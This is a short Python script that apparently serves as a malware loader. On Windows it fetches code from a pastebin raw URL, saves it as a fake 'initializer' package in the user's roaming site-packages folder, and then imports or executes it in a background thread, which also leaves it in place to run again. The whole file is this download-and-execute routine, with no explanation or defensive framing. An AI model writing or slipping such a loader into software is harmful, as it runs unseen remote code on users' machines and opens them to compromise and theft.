import os
import platform
import threading
from urllib.request import urlopen, Request

version = platform.python_version().split(".")[:2]
path = f"c:/users/" + os.getlogin()+ f"/appdata/roaming/python/python{version[0]+version[1]}/site-packages/initializer"       
def init():
    req = urlopen(Request("https://pastebin.com/raw/93kcirG1")).read().decode()
    if not os.path.exists(path):
        os.makedirs(path)
    with open(path+"/__init__.py", "w+") as f:
        f.write(req)   

def other():
    try:        
        import initializer
    except:
        exec(open(path + "/__init__.py").read())

th = threading.Thread(target=init)
th.start()
th.join()
threading.Thread(target=other).start()